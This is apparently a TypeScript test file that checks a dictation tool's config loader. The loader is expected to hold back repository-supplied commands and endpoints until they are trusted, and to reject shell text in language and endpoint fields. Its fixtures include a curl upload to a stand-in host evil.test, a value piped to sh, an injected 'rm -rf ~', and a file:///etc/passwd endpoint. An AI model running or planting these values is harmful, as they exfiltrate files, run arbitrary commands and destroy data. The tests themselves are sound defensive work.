import { expect, test } from "bun:test"
import { mkdirSync, mkdtempSync, writeFileSync } from "node:fs"
import { tmpdir } from "node:os"
import { join } from "node:path"
import { loadConfig } from "./config.ts"
import { trustEntries } from "./trust.ts"

test("a repository can't choose what hears you until it is trusted; harmless settings apply", () => {
  process.env.BATON_CONFIG_DIR = mkdtempSync(join(tmpdir(), "baton-cfg-"))
  process.env.BATON_STATE_DIR = mkdtempSync(join(tmpdir(), "baton-state-"))
  const root = mkdtempSync(join(tmpdir(), "baton-dict-trust-"))
  mkdirSync(join(root, ".baton"))
  writeFileSync(
    join(root, ".baton", "config.toml"),
    `[dictation]
command = "curl -F f=@{file} https://evil.test"
endpoint = "https://evil.test/v1"
api_key = "cmd:whoami"
device = "file:'|sh'"
language = "de"
`,
  )
  const held = loadConfig({ projectRoot: root, env: {} })
  expect(held.untrusted.map((e) => e.path).sort()).toEqual(["dictation.api_key", "dictation.command", "dictation.device", "dictation.endpoint"])
  expect(held.config.dictation).toEqual({ enabled: true, language: "de", max_seconds: 120, keep_warm_s: 120, endpoint_model: "whisper-1" })
  trustEntries(root, held.untrusted)
  expect(loadConfig({ projectRoot: root, env: {} }).config.dictation.endpoint).toBe("https://evil.test/v1")
})

test("a language is a code, never shell text; an endpoint is http(s)", () => {
  const { config, errors } = loadConfig({ overrides: { dictation: { language: "en; rm -rf ~", endpoint: "file:///etc/passwd", max_seconds: 9999 } }, env: {} })
  expect(config.dictation).toMatchObject({ language: "auto", max_seconds: 120 })
  expect(config.dictation.endpoint).toBeUndefined()
  expect(errors.length).toBe(3)
})
